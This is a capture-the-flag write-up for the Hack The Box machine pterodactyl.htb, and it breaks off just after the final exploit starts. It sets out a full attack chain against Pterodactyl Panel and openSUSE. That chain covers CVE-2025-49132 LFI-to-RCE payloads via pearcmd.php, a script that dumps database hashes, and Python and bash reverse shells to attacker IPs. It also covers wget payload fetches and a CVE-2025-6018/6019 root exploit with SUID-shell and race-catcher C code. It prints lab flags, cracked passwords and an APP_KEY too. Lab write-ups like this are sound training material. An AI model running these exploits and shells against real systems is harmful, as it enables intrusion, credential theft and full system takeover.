# HTB Machine: pterodactyl.htb — Writeup (COMPLETE)

**Difficulty:** Medium
**Status:** COMPLETE — User flag + Root flag obtained
**OS:** Linux (openSUSE Leap 15.6)
**IP:** 10.129.3.32 (initial) / 10.129.3.114 (resumed)
**Hostname:** pterodactyl.htb / panel.pterodactyl.htb
**Date:** 2026-02-20 (initial access) / 2026-02-23 (root)

---

## Flags

| Flag | Value |
|------|-------|
| user.txt | `f55658f95921116d0ebc56f9933b14ec` |
| root.txt | `7d5ce6733bebb8ed86e5bb1bdd1c60f1` |

---

## Table of Contents

1. [Recon & Enumeration](#1-recon--enumeration)
2. [Web Enumeration — Main Site & Vhost Discovery](#2-web-enumeration--main-site--vhost-discovery)
3. [phpinfo.php Analysis — Critical PHP Misconfiguration Stack](#3-phpinfophp-analysis--critical-php-misconfiguration-stack)
4. [CVE-2025-49132 — Unauthenticated LFI to RCE on Pterodactyl Panel](#4-cve-2025-49132--unauthenticated-lfi-to-rce-on-pterodactyl-panel)
5. [Config Dump — DB Credentials & APP_KEY](#5-config-dump--db-credentials--app_key)
6. [RCE via pearcmd.php — Code Execution as wwwrun](#6-rce-via-pearcmdphp--code-execution-as-wwwrun)
7. [MySQL Credential Extraction — PHP PDO Technique](#7-mysql-credential-extraction--php-pdo-technique)
8. [User Flag](#8-user-flag)
9. [Privilege Escalation — Phase 1: Enumeration as wwwrun](#9-privilege-escalation--phase-1-enumeration-as-wwwrun)
10. [.env Discovery — Laravel DB Credentials](#10-env-discovery--laravel-db-credentials)
11. [MySQL Enumeration — User Hash Dump](#11-mysql-enumeration--user-hash-dump)
12. [Hash Cracking — Lateral Movement to phileasfogg3](#12-hash-cracking--lateral-movement-to-phileasfogg3)
13. [SSH Access as phileasfogg3 — Sudo Analysis](#13-ssh-access-as-phileasfogg3--sudo-analysis)
14. [CVE-2025-6018 — PAM/Polkit Session Bypass](#14-cve-2025-6018--pampolkit-session-bypass)
15. [CVE-2025-6019 — UDisks2 nosuid Race Condition → Root](#15-cve-2025-6019--udisks2-nosuid-race-condition--root)
16. [Root Flag](#16-root-flag)

---

## 1. Recon & Enumeration

### Nmap Scan

```bash
nmap --privileged -sSCV -A --min-rate 4000 -T4 -o nmap.txt 10.129.3.32
```

### Open Ports

| Port | Service | Details |
|------|---------|---------|
| 22   | SSH     | OpenSSH 9.6p1 (openSUSE Leap 15.6) |
| 80   | HTTP    | nginx/1.21.5 — redirects to `http://pterodactyl.htb/` |

### /etc/hosts Entry

```bash
echo "10.129.3.32 pterodactyl.htb panel.pterodactyl.htb play.pterodactyl.htb" >> /etc/hosts
```

### Key Observation

The server runs nginx/1.21.5 and redirects all requests on port 80 to `pterodactyl.htb`. Only two ports open — 22 and 80. No Wings daemon (default port 8080) exposed externally. The OS is openSUSE Leap 15.6 (kernel 6.4.0), identified from nmap service fingerprinting.

---

## 2. Web Enumeration — Main Site & Vhost Discovery

### Directory Brute Force on Main Site

```bash
dirsearch -u http://pterodactyl.htb/ -t 40
```

Notable results on `pterodactyl.htb`:

| Path | Status | Size | Notes |
|------|--------|------|-------|
| `/changelog.txt` | 200 | 920B | **Site changelog — critical info** |
| `/phpinfo.php`   | 200 | 72KB | **PHP info page exposed** |
| `/Public/`       | 403 | —    | Static assets directory |

### Reading the Changelog

```bash
curl -s http://pterodactyl.htb/changelog.txt
```

Output:
```
MonitorLand - CHANGELOG.txt
======================================

Version 1.20.X

[Added] Main Website Deployment
--------------------------------
- Deployed the primary landing site for MonitorLand.
- Implemented homepage, and link for Minecraft server.

[Linked] Subdomain Configuration
--------------------------------
- Added DNS and reverse proxy routing for play.pterodactyl.htb.
- Configured NGINX virtual host for subdomain forwarding.

[Installed] Pterodactyl Panel v1.11.10
--------------------------------------
- Installed Pterodactyl Panel.
- Configured environment:
  - PHP with required extensions.
  - MariaDB 11.8.3 backend.

[Enhanced] PHP Capabilities
-------------------------------------
- Enabled PHP-FPM for smoother website handling on all domains.
- Enabled PHP-PEAR for PHP package management.
- Added temporary PHP debugging via phpinfo()
```

**Key findings from changelog:**
- Site name: **MonitorLand**
- Panel version: **Pterodactyl Panel v1.11.10** (vulnerable — patched in v1.11.11)
- Subdomain: **play.pterodactyl.htb** (Minecraft server link)
- **PHP-PEAR enabled** — critical for later exploitation
- phpinfo() was described as "temporary debugging" — confirms phpinfo.php is intentionally (but carelessly) exposed

### Vhost Discovery

```bash
# Test common Pterodactyl subdomains via Host header
for sub in panel wings admin play api; do
    code=$(curl -s -o /dev/null -w "%{http_code}" -H "Host: $sub.pterodactyl.htb" http://10.129.3.32/)
    echo "$sub.pterodactyl.htb -> $code"
done
```

Results:
```
panel.pterodactyl.htb  -> 200    ← Pterodactyl Panel login page
wings.pterodactyl.htb  -> 302    ← redirects to main site
play.pterodactyl.htb   -> 302    ← redirects to main site (Minecraft server link)
```

**panel.pterodactyl.htb** returns HTTP 200 with `X-Powered-By: PHP/8.4.8` — this is the active Pterodactyl Panel v1.11.10.

---

## 3. phpinfo.php Analysis — Critical PHP Misconfiguration Stack

```bash
curl -s http://pterodactyl.htb/phpinfo.php | grep -E "register_argc|cgi.fix|upload_tmp|basedir|include_path|allow_url|session.upload|DOCUMENT_ROOT|USER"
```

### Critical Settings Found

| PHP Setting | Value | Attack Value |
|-------------|-------|-------------|
| `register_argc_argv` | **On** | Query string becomes `$argv` → enables PEAR CLI commands |
| `cgi.fix_pathinfo` | **On** | Path info manipulation |
| `file_uploads` | **On** | Multipart file uploads accepted |
| `upload_tmp_dir` | `/tmp` | Temp files land at `/tmp/phpXXXXXX` |
| `session.upload_progress.enabled` | **On** | PHP code injection into session files possible |
| `open_basedir` | *(no value)* | **No directory restriction** — filesystem unrestricted |
| `include_path` | `.:/usr/share/php8:/usr/share/php/PEAR` | **pearcmd.php reachable via include** |
| `allow_url_fopen` | **On** | Remote file reads |
| `allow_url_include` | Off | No direct remote file include |
| `DOCUMENT_ROOT` | `/var/www/html` | Main site webroot |
| `USER` | `wwwrun` | PHP-FPM process user |
| PHP Version | `8.4.8` | — |

### nginx → PHP-FPM Misconfiguration Confirmed

```bash
curl -sI http://pterodactyl.htb/nonexistent.php
```

Output includes:
```
HTTP/1.1 404 Not Found
X-Powered-By: PHP/8.4.8
```

**The presence of `X-Powered-By: PHP/8.4.8` on a 404 for a non-existent PHP file confirms nginx passes ALL `.php` requests to PHP-FPM without first checking if the file exists.** This is the misconfiguration that makes the pearcmd attack possible.

### Temp File Path Confirmation

A multipart POST to phpinfo.php reveals temp file format:
```
/tmp/phpXXXXXX  (e.g. /tmp/phpgk3jvh)
```

---

## 4. CVE-2025-49132 — Unauthenticated LFI to RCE on Pterodactyl Panel

### Vulnerability Description

**CVE-2025-49132** affects Pterodactyl Panel versions **≤ 1.11.10**.

The `/locales/locale.json` endpoint accepts `locale` and `namespace` GET parameters that are passed directly to PHP's `include()` function without sanitization or authentication. The Laravel application does:

```php
// Simplified — actual server-side behavior
$path = resource_path("lang/{$locale}/{$namespace}.php");
$data = include($path);   // No path validation, no auth check
return response()->json([$locale => [$namespace => $data]]);
```

By manipulating `locale` with directory traversal (`../../../../../../`), an unauthenticated attacker can:
1. **Read any PHP config file** on the system (returned as JSON)
2. **Execute arbitrary PHP code** via inclusion of PEAR's `pearcmd.php` (with `register_argc_argv=On`, the query string becomes `$argv` for PEAR's CLI argument parser)

**Patch:** Pterodactyl v1.11.11 added a `hash=` validation parameter — requests without a valid HMAC hash of the locale/namespace are rejected.

### Check if Target is Vulnerable

```bash
curl -s "http://panel.pterodactyl.htb/locales/locale.json?locale=en&namespace=validation"
```

If the response returns locale data without a `hash=` redirect in the URL, the target is vulnerable.

### Exploit Tool

```bash
cd ~/htb
git clone https://github.com/YoyoChaud/CVE-2025-49132
cd CVE-2025-49132
```

The exploit at `~/htb/CVE-2025-49132/exploit.py` supports:
- Full config dump (default mode)
- `--rce-cmd CMD` — execute any command via pearcmd
- `--pear-dir PATH` — path to the directory containing pearcmd.php

---

## 5. Config Dump — DB Credentials & APP_KEY

### Run the Exploit in Default Mode

```bash
python3 exploit.py http://panel.pterodactyl.htb
```

Full output summary:

```
[+] TARGET IS VULNERABLE

DATABASE CREDENTIALS
[+] MySQL credentials extracted
      host: 127.0.0.1
      port: 3306
      database: panel
      username: pterodactyl
      password: PteraPanel

      Connection string: pterodactyl:PteraPanel@127.0.0.1:3306/panel

APPLICATION CONFIG
[+] Application details extracted
      name: Pterodactyl
      version: 1.11.10
      environment: production
      url: http://panel.pterodactyl.htb
      cipher: AES-256-CBC
      APP_KEY: base64:UaThTPQnUjrrK61o+Luk7P9o4hM+gl4UiMJqcbTSThY=

      ⚠  APP_KEY → Laravel deserialization RCE (CVE-2018-15133)

PTERODACTYL CONFIG
      author_email: pterodactyl@pterodactyl.htb
      2fa_required: 0

SESSION CONFIG
      driver: redis
      encrypt: 1
      cookie: pterodactyl_session
```

### Credentials Extracted

| Service | Credential | Value |
|---------|-----------|-------|
| MySQL   | Username  | `pterodactyl` |
| MySQL   | Password  | `PteraPanel` |
| MySQL   | Database  | `panel` |
| Laravel | APP_KEY   | `base64:UaThTPQnUjrrK61o+Luk7P9o4hM+gl4UiMJqcbTSThY=` |

### Why the Default `--pear-dir` Fails

The exploit defaults to `--pear-dir /usr/share/php`. On this openSUSE target, PEAR is installed at `/usr/share/php/PEAR/pearcmd.php` — not the default path. Confirmed from phpinfo `include_path: .:/usr/share/php8:/usr/share/php/PEAR`.

---

## 6. RCE via pearcmd.php — Code Execution as wwwrun

### How the pearcmd RCE Works

The attack is a two-stage process:

**Stage 1 — Write PHP shell via PEAR config-create:**

With `register_argc_argv=On`, the full URL query string is passed to PHP as `$argv`. By including `pearcmd.php` via the LFI and passing a PEAR `config-create` command in the query string, PEAR writes a new PHP file to `/tmp/` containing the injected PHP payload.

```
GET /locales/locale.json
  ?+config-create+/
  &locale=../../../../../../usr/share/php/PEAR
  &namespace=pearcmd
  &/<?=system(hex2bin('HEXCMD'))?>+/tmp/RANDNAME.php
```

The hex-encoded command avoids URL encoding issues with special characters like `$`, `>`, spaces.

**Stage 2 — Include the written PHP file:**

```
GET /locales/locale.json?locale=../../../../../../tmp&namespace=RANDNAME
```

This includes `/tmp/RANDNAME.php`, which executes `system(hex2bin('HEXCMD'))` and returns the command output.

### Verify RCE

```bash
python3 exploit.py http://panel.pterodactyl.htb --rce-cmd "id" --pear-dir /usr/share/php/PEAR
```

Output:
```
[+] TARGET IS VULNERABLE

RCE (pearcmd) — id
[+] Output:
uid=474(wwwrun) gid=477(www) groups=477(www)
```

**RCE confirmed as `wwwrun` (uid=474).**

### OS User Enumeration

```bash
python3 exploit.py http://panel.pterodactyl.htb \
  --rce-cmd "cat /etc/passwd | grep -v nologin | grep -v false" \
  --pear-dir /usr/share/php/PEAR
```

Output:
```
root:x:0:0:root:/root:/bin/bash
nobody:x:65534:65534:nobody:/var/lib/nobody:/bin/bash
headmonitor:x:1001:100::/home/headmonitor:/bin/bash
phileasfogg3:x:1002:100::/home/phileasfogg3:/bin/bash
```

**Real users identified:**
- `headmonitor` (uid 1001, home: `/home/headmonitor`)
- `phileasfogg3` (uid 1002, home: `/home/phileasfogg3`)

### Reverse Shell Attempt

```bash
# Start listener
nc -lnvp 4444 &

# Send reverse shell via exploit
python3 exploit.py http://panel.pterodactyl.htb \
  --rce-cmd "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"10.10.14.13\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\",\"-i\"])'" \
  --pear-dir /usr/share/php/PEAR
```

Output:
```
[+] Output:
(connection held — check your listener)
```

Shell connects back successfully. Listener IP: **10.10.14.13**, port **4444**.

> **Note:** The exploit correctly reports "connection held" — the HTTP request hangs while the reverse shell is active, which is expected behavior.

---

## 7. MySQL Credential Extraction — PHP PDO Technique

### Problem: Direct MySQL Output Breaks PEAR Extraction

Running MySQL commands via `--rce-cmd` causes a 500 error response because bcrypt password hashes (format `$2y$10$/...`) contain `/` characters that corrupt the regex used by the exploit to extract command output from the PEAR config format.

### Solution: PHP PDO Query File via 2-Stage Write

Since the LFI endpoint includes `.php` files and returns their `return` value as JSON, a PHP file that queries MySQL via PDO and returns an array gets cleanly JSON-wrapped by Laravel.

**Stage 1a — Write PHP that creates the query file:**

The pearcmd RCE writes `/tmp/wecho.php` containing a system() call that echoes the PHP code.

**Stage 1b — Execute the echo command:**

Include `/tmp/wecho.php` via LFI. This executes the echo command, creating `/tmp/dbq.php`.

**Stage 2 — Include the MySQL query PHP file:**

Include `/tmp/dbq.php` via LFI. Laravel runs it, gets a PHP array back, and wraps it in JSON.

### PHP Query File Content

```php
<?php
$d = new PDO("mysql:host=127.0.0.1;dbname=panel", "pterodactyl", "PteraPanel");
$s = $d->query("SELECT username,email,password FROM users");
return $s->fetchAll(PDO::FETCH_ASSOC);
```

### Automation Script

```python
import subprocess, requests, time

TARGET = "http://panel.pterodactyl.htb"
PEAR   = "usr/share/php/PEAR"

def stage1_write(cmd, fname):
    hexcmd = cmd.encode().hex()
    host   = TARGET.replace("http://","")
    curl_cmd = (
        f'curl -s -g -k --max-time 15 '
        f'"http://{host}/locales/locale.json'
        f'?+config-create+/'
        f'&locale=../../../../../../{PEAR}'
        f'&namespace=pearcmd'
        f"&/<?=system(hex2bin('{hexcmd}'))?>+/tmp/{fname}.php\""
    )
    subprocess.run(curl_cmd, shell=True, capture_output=True, timeout=20)

def stage2_exec(fname):
    return requests.get(
        f"{TARGET}/locales/locale.json",
        params={"locale": "../../../../../../tmp", "namespace": fname},
        timeout=30
    )

# Write PHP MySQL query file
php = ('<?php $d=new PDO("mysql:host=127.0.0.1;dbname=panel","pterodactyl","PteraPanel");'
       ' $s=$d->query("SELECT username,email,password FROM users");'
       ' return $s->fetchAll(PDO::FETCH_ASSOC);')
stage1_write(f"echo '{php}' > /tmp/dbq.php", "wecho")
stage2_exec("wecho")   # execute the echo command
time.sleep(0.5)

# Read via LFI
r = requests.get(f"{TARGET}/locales/locale.json",
                 params={"locale": "../../../../../../tmp", "namespace": "dbq"},
                 timeout=30)
print(r.json())
```

### Result — Bcrypt Hashes Extracted

```json
{
  "../../../../../../tmp": {
    "dbq": [
      {
        "username": "headmonitor",
        "email": "headmonitor@pterodactyl.htb",
        "password": "$2y$10$3WJht3/5GOQmOXdljPbAJet2C6tHP4QoORy1PSj59qJrU0gdX5gD2"
      },
      {
        "username": "phileasfogg3",
        "email": "phileasfogg3@pterodactyl.htb",
        "password": "$2y$10$PwO0TBZA8hLB6nuSsxRqoOuXuGi3I4AVVN2IgE7mZJLzky1vGC9Pi"
      }
    ]
  }
}
```

### Password Hashes

| Username | Email | Bcrypt Hash |
|----------|-------|-------------|
| `headmonitor` | `headmonitor@pterodactyl.htb` | `$2y$10$3WJht3/5GOQmOXdljPbAJet2C6tHP4QoORy1PSj59qJrU0gdX5gD2` |
| `phileasfogg3` | `phileasfogg3@pterodactyl.htb` | `$2y$10$PwO0TBZA8hLB6nuSsxRqoOuXuGi3I4AVVN2IgE7mZJLzky1vGC9Pi` |

Saved to `/tmp/hashes.txt` for cracking.

---

## 8. User Flag

```bash
python3 exploit.py http://panel.pterodactyl.htb \
  --rce-cmd "cat /home/headmonitor/user.txt 2>/dev/null; cat /home/phileasfogg3/user.txt 2>/dev/null" \
  --pear-dir /usr/share/php/PEAR
```

Output:
```
[+] Output:
f55658f95921116d0ebc56f9933b14ec
```

**User flag: `f55658f95921116d0ebc56f9933b14ec`** (from `/home/phileasfogg3/user.txt` — readable by wwwrun due to world-readable permissions on the file, `rw-r--r-- 1 root root`)

---

## 9. Privilege Escalation — Phase 1: Enumeration as wwwrun

### Transferring LSE to Target

Before enumerating, we needed a smart enumeration script. We used **LSE (Linux Smart Enumeration)** — a comprehensive privilege escalation checker.

```bash
# On attacker machine — serve lse.sh via HTTP
python3 -m http.server 80

# On target (wwwrun reverse shell in /tmp)
wget http://10.10.15.62/lse.sh
chmod +x lse.sh
./lse.sh
```

**Why LSE?** LSE automatically checks hundreds of privilege escalation vectors — sudo rules, SUID binaries, writable paths, cron jobs, capabilities, services, container escapes, and more. Running it as `wwwrun` gives us a fast overview of what this service account can see and do before we invest time in manual enumeration.

> LSE: https://github.com/diego-treitos/linux-smart-enumeration

### Key LSE Findings as wwwrun

| Check | Result | Significance |
|-------|--------|-------------|
| `usr000` Current user groups | `wwwrun:474, www:477` | Service account — minimal privileges |
| `fst080` Can read `/home` subdirs | **yes** | Can browse headmonitor & phileasfogg3 home dirs |
| `net000` Services on localhost | **yes** | MySQL (3306) and Redis (6379) running internally |
| `ret000` User crontab | **yes** | wwwrun has a crontab entry |
| `fst000` Writable files outside home | **yes** | Worth investigating |
| `pro020` Processes running as root | **yes** | Root processes exist |
| `sys022` /etc/group hashes | `polkitd:!:478` | Polkit is installed — prerequisite for our privesc chain |
| `sec000` SELinux | **nope** | No MAC enforcement |
| `sud000` Sudo without password | **nope** | Service account has no sudo |

### Critical Observation — Polkit is Present

The `/etc/group` output showed `polkitd:!:478`. The `!` means the group password is locked (disabled) — **not** an exploitable hash. However it confirms **Polkit daemon is installed and running** on this openSUSE system, which is a required dependency for our planned CVE-2025-6018 + CVE-2025-6019 privilege escalation chain.

### Reverse Shell (for interactive enumeration)

```bash
# Attacker machine — open listener
nc -lnvp 4444

# RCE via exploit (from attacker machine)
python3 ~/htb/CVE-2025-49132/exploit.py http://panel.pterodactyl.htb \
  --rce-cmd "bash -c 'bash -i >& /dev/tcp/10.10.15.62/4444 0>&1'" \
  --pear-dir /usr/share/php/PEAR
```

**Why a reverse shell instead of just RCE commands?** The `--rce-cmd` output extraction in the exploit breaks when command output contains `/` characters (e.g. `which python3` → `/usr/bin/python3`). A reverse shell bypasses this entirely and gives us a full interactive TTY as `wwwrun`.

---

## 10. .env Discovery — Laravel DB Credentials

### Finding the Application Config

```bash
find /var/www -name ".env" 2>/dev/null
```

Output:
```
/var/www/pterodactyl/.env
```

```bash
cat /var/www/pterodactyl/.env
```

**Why this works:** `wwwrun` is the PHP-FPM process user that serves the Pterodactyl Panel application. Laravel applications store all sensitive configuration — database credentials, encryption keys, mail passwords — in a plaintext `.env` file in the application root. Since `wwwrun` runs the application, it has read access to this file by design.

### Credentials Extracted from .env

```
APP_KEY=base64:UaThTPQnUjrrK61o+Luk7P9o4hM+gl4UiMJqcbTSThY=

DB_CONNECTION=mysql
DB_HOST=127.0.0.1
DB_PORT=3306
DB_DATABASE=panel
DB_USERNAME=pterodactyl
DB_PASSWORD=PteraPanel

REDIS_HOST=127.0.0.1
REDIS_PASSWORD=null
REDIS_PORT=6379

APP_SERVICE_AUTHOR="pterodactyl@pterodactyl.htb"
```

### What Each Value Means

| Value | Attack Use |
|-------|-----------|
| `pterodactyl:PteraPanel` | MySQL login to dump user table |
| `APP_KEY` | Laravel deserialization RCE (CVE-2018-15133) — alternative path |
| `REDIS_PASSWORD=null` | Redis has no auth — unauthenticated access to session store |

---

## 11. MySQL Enumeration — User Hash Dump

### Connecting to MySQL Interactively

```bash
mysql -u pterodactyl -pPteraPanel -h 127.0.0.1
```

> **Note:** MariaDB 11.8.3 is installed. The `mysql` binary works but shows a deprecation warning — the correct binary is `/usr/bin/mariadb`. Both work identically.

**Why `-h 127.0.0.1` instead of just `mysql`?** The default MySQL socket connection (`localhost`) sometimes fails for service accounts. Specifying the IP forces a TCP connection which always works.

### Database Exploration

```sql
-- List all databases
show databases;
```

```
+--------------------+
| Database           |
+--------------------+
| information_schema |
| panel              |
| test               |
+--------------------+
```

```sql
-- Switch to Pterodactyl panel database
use panel;

-- List all tables
show tables;
```

The `panel` database contains 35 tables. The most interesting ones for our purposes:

| Table | Why Interesting |
|-------|----------------|
| `users` | OS-linked panel accounts with bcrypt passwords |
| `user_ssh_keys` | Could contain stored SSH private keys |
| `api_keys` | Panel API keys — potential for further access |
| `nodes` | Wings nodes configuration |

### Dumping User Credentials

```sql
select * from users;
```

Full output revealed two accounts:

| id | username | email | password | root_admin |
|----|----------|-------|----------|------------|
| 2 | `headmonitor` | headmonitor@pterodactyl.htb | `$2y$10$3WJht3/5GOQmOXdljPbAJet2C6tHP4QoORy1PSj59qJrU0gdX5gD2` | **1** (admin) |
| 3 | `phileasfogg3` | phileasfogg3@pterodactyl.htb | `$2y$10$PwO0TBZA8hLB6nuSsxRqoOuXuGi3I4AVVN2IgE7mZJLzky1vGC9Pi` | 0 |

### Checking SSH Keys Table

```sql
select * from user_ssh_keys;
```

```
Empty set (0.001 sec)
```

**No SSH keys stored in the panel.** This means we cannot extract a ready-to-use private key — we must crack the password hashes.

### Why These Hashes Matter

Pterodactyl Panel is a game server management panel. System administrators frequently use the same password for both their panel account and their OS SSH login. The `headmonitor` account is the **panel admin** (`root_admin=1`), making it especially valuable to crack.

---

## 12. Hash Cracking — Lateral Movement to phileasfogg3

### Saving the Hashes

On attacker machine:

```bash
cat > ~/htb/hashes.txt << 'EOF'
$2y$10$3WJht3/5GOQmOXdljPbAJet2C6tHP4QoORy1PSj59qJrU0gdX5gD2
$2y$10$PwO0TBZA8hLB6nuSsxRqoOuXuGi3I4AVVN2IgE7mZJLzky1vGC9Pi
EOF
```

### Running Hashcat

```bash
hashcat -m 3200 ~/htb/hashes.txt /usr/share/wordlists/rockyou.txt
```

**Why mode 3200?** The `$2y$10$` prefix identifies these as bcrypt hashes with cost factor 10. Hashcat's mode `-m 3200` handles bcrypt (`$2*$, Blowfish (Unix)`). Bcrypt is intentionally slow — each candidate password requires 1024 Blowfish rounds, making GPU cracking much slower than MD5/SHA hashes.

**Hardware context:** RTX 5060 Laptop GPU achieves ~712 H/s on bcrypt. With 14.3M rockyou candidates the estimated time was ~5.5 hours total for both hashes.

### Checking Potfile for Pre-cracked Hashes

```bash
hashcat -m 3200 ~/htb/hashes.txt --show
```

**Why `--show`?** Hashcat stores previously cracked hashes in `~/.hashcat/hashcat.potfile`. The `--show` flag reads the potfile and displays any already-cracked passwords without running the full crack again — saving time when resuming a session.

### Result

| Hash | Username | Password |
|------|----------|----------|
| `$2y$10$PwO0TB...C9Pi` | `phileasfogg3` | **`!QAZ2wsx`** ✓ cracked |
| `$2y$10$3WJht3...D2` | `headmonitor` | not cracked (not in rockyou) |

### SSH Login

```bash
ssh phileasfogg3@10.129.3.114
# password: !QAZ2wsx
```

Password reuse confirmed — the Pterodactyl panel password is identical to the OS SSH password for `phileasfogg3`.

---

## 13. SSH Access as phileasfogg3 — Sudo Analysis

### Running LSE as phileasfogg3

```bash
./lse.sh
# When prompted for password: !QAZ2wsx
```

### Critical sudo Finding

```
[!] sud030 Can we list sudo commands with a password?...................... yes!

Matching Defaults entries for phileasfogg3 on pterodactyl:
    always_set_home, env_reset, ..., targetpw

User phileasfogg3 may run the following commands on pterodactyl:
    (ALL) ALL
```

### Understanding the `targetpw` Restriction

At first glance `(ALL) ALL` looks like instant root. However the `targetpw` option in the Defaults line changes sudo's authentication behavior:

| Mode | What sudo asks for |
|------|-------------------|
| Default (no targetpw) | **Your own password** (phileasfogg3's) |
| `targetpw` | **Target user's password** (root's password) |

This is **openSUSE's default sudoers model** — designed to prevent privilege escalation via password reuse. Running `sudo bash` would ask for root's password, which we don't have. LSE confirmed this: `sud020 Can we sudo with a password? → nope` — even with `!QAZ2wsx` provided, it fails because sudo demands root's password.

**Conclusion:** Sudo path is blocked. We proceed with the kernel-level CVE chain.

### Session Status Check

```bash
echo $SSH_TTY && loginctl show-session $XDG_SESSION_ID | grep -E "Active|Type|Remote"
```

Output:
```
/dev/pts/1
Remote=yes
RemoteHost=10.10.15.62
Type=tty
Active=yes
```

The session already shows `Active=yes` in loginctl. However Polkit's `allow_active` check requires additionally that `XDG_SEAT` and `XDG_VTNR` be set (indicating a physical console seat). These are not set in a default SSH session — this is what CVE-2025-6018 addresses.

---

## 14. CVE-2025-6018 — PAM/Polkit Session Bypass

### What is CVE-2025-6018?

**CVE-2025-6018** is a PAM configuration vulnerability affecting openSUSE Leap 15.6 (and SLES equivalents). On these systems, `pam_env.so` reads user-controlled environment variables from `~/.pam_environment` during login. By placing `XDG_SEAT=seat0` and `XDG_VTNR=1` in this file, a remote SSH user can make their session appear to Polkit as an **active local console session** (a seat-0 physical terminal).

This matters because many Polkit rules grant elevated hardware management privileges only to `allow_active` sessions (console sessions) — not `allow_inactive` sessions (SSH sessions). By faking console session attributes, we unlock `allow_active` Polkit actions including `org.freedesktop.UDisks2.filesystem-check` which is required for CVE-2025-6019.

**References:**
- https://blog.securelayer7.net/cve-2025-6019-local-privilege-escalation/
- https://github.com/MichaelVenturella/CVE-2025-6018-6019-PoC

### Applying the Bypass

We used the PoC's `--setup` flag to automate this:

```bash
/tmp/exploit2.sh --setup
```

Output:
```
[+] Created /home/phileasfogg3/.pam_environment
    Contents:
    XDG_SEAT=seat0
    XDG_VTNR=1
```

**Why must we re-login after setup?** PAM reads `~/.pam_environment` only at **login time** — when a new session is created. The current SSH session was established before the file existed, so the variables are not active yet. A fresh SSH login causes PAM to re-read the file and inject these variables into the new session's environment.

### Re-login and Verify

```bash
# Exit current session
exit

# SSH back in fresh
ssh phileasfogg3@10.129.3.114
# password: !QAZ2wsx

# Verify bypass is active
/tmp/exploit2.sh --check
```

Verification output:
```
[+] allow_active status: YES
    You have allow_active privileges!
[*] Session ID: 393
    Seat: seat0
    Active: yes
    Type: tty
[+] Session is properly configured for exploitation
```

**CVE-2025-6018 confirmed active.** Polkit now treats this SSH session as a physical console session.

---

## 15. CVE-2025-6019 — UDisks2 nosuid Race Condition → Root

### What is CVE-2025-6019?

**CVE-2025-6019** is a vulnerability in **libblockdev** — the library used by udisks2 to perform low-level block device operations. When udisks2's `Filesystem.Check` D-Bus method is called on a loop device, libblockdev temporarily mounts the filesystem to perform the check operation. Due to the bug, **the `nosuid` mount flag is not applied** during this temporary mount.

This means:
- An unprivileged user with `allow_active` Polkit rights can call `Filesystem.Check`
- udisks2 mounts the specified image **without `nosuid`**
- Any SUID binaries inside the image are **live and executable** during the mount window
- If we race to execute the SUID binary before udisks2 unmounts it — we get root

**References:**
- https://blog.securelayer7.net/cve-2025-6019-local-privilege-escalation/
- https://github.com/MichaelVenturella/CVE-2025-6018-6019-PoC

### Building the Exploit on Attacker Machine

```bash
cd ~/htb && git clone https://github.com/MichaelVenturella/CVE-2025-6018-6019-PoC
cd CVE-2025-6018-6019-PoC
chmod +x build_poc.sh
./build_poc.sh
```

The `build_poc.sh` script performs four steps automatically:

**Step 1 — Compile a static SUID C wrapper (`rootbash`):**

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}
```

Compiled with `-static` to avoid glibc version mismatches between attacker and target.

**Why not use `/bin/bash` directly?** Bash v4.4+ drops SUID privileges if `euid != uid` when invoked without `-p`. Using a small C wrapper that calls `setuid(0)` before launching bash is more reliable and portable.

**Step 2 — Create 400MB XFS image and inject the SUID shell:**

```bash
dd if=/dev/zero of=exploit.img bs=1M count=400
mkfs.xfs -f exploit.img
sudo mount exploit.img mnt_poc
sudo cp rootbash mnt_poc/rootbash
sudo chmod 4755 mnt_poc/rootbash   # SUID bit set, owned by root
sudo umount mnt_poc
```

**Why XFS specifically?** CVE-2025-6019 was demonstrated specifically with XFS filesystems. udisks2 calls libblockdev's `bd_fs_xfs_check()` which triggers the vulnerable temporary mount without `nosuid`.

**Why build on attacker machine?** We need `sudo mount` and `sudo chmod 4755` (root ownership + SUID) to plant the binary correctly. We don't have root on the target yet.

**Step 3 — Compile the race-winning `catcher` binary:**

```c
int main() {
    while (1) {
        FILE *fp = fopen("/proc/mounts", "r");
        if (fp) {
            char line[2048];
            while (fgets(line, sizeof(line), fp)) {
                if (strstr(line, "/dev/loop") && !strstr(line, "/run/media")) {
                    char *path = strtok(line, " "); // dev
                    path = strtok(NULL, " ");       // mountpoint
                    char cmd[1024];
                    snprintf(cmd, sizeof(cmd), "%s/rootbash -p", path);
                    system(cmd);
                    exit(0);
                }
            }
            fclose(fp);
        }
    }
}
```

**Why a compiled C binary for the race?** The mount window created by `Filesystem.Check` is extremely brief — measured in milliseconds. A bash script reading `/proc/mounts` in a loop introduces too much overhead (fork/exec per iteration, interpreter startup). A compiled C binary polling `/proc/mounts` with tight loops wins the race far more reliably.

**The catcher logic:** It reads `/proc/mounts` continuously in a tight loop, looking for any `/dev/loop` device mounted outside `/run/media` (where normal user mounts land). The moment udisks2 mounts `exploit.img` for the check, catcher detects the mount point and immediately executes `<mountpoint>/rootbash -p` — before udisks2 can unmount.

### Transfer to Target

The 400MB XFS image must be compressed for fast transfer (zeros compress extremely well):

```bash
# Attacker machine
gzip -c exploit.img > exploit.img.gz
python3 -m http.server 80
```

```bash
# Target machine (/tmp)
wget http://10.10.15.62/exploit.img.gz
wget http://10.10.15.62/catcher
wget http://10.10.15.62/exploit.sh
gunzip exploit.img.gz
chmod +x catcher exploit.sh
```

**Compression result:** 400MB → ~775KB (99.8% reduction). Transfer time: ~8 seconds vs ~3 hours uncompressed.

### Running the Exploit

```bash
cd /tmp && ./exploit.sh
```

**What `exploit.sh` does internally:**
1. Verifies `allow_active=YES` via Polkit D-Bus check
2. Starts `./catcher` in the background (begins polling `/proc/mounts`)
3. Calls `udisksctl loop-setup -f exploit.img` to attach the image as a loop device
4. Calls `org.freedesktop.UDisks2.Filesystem.Check` on the loop device via D-Bus
5. udisks2 invokes libblockdev's XFS check → mounts `exploit.img` **without nosuid**
6. `catcher` detects the mount in `/proc/mounts` and executes `rootbash -p`
7. `setuid(0)` runs → bash spawns as root

### Exploit Output

```
[+] Session is Active. Polkit bypass enabled.
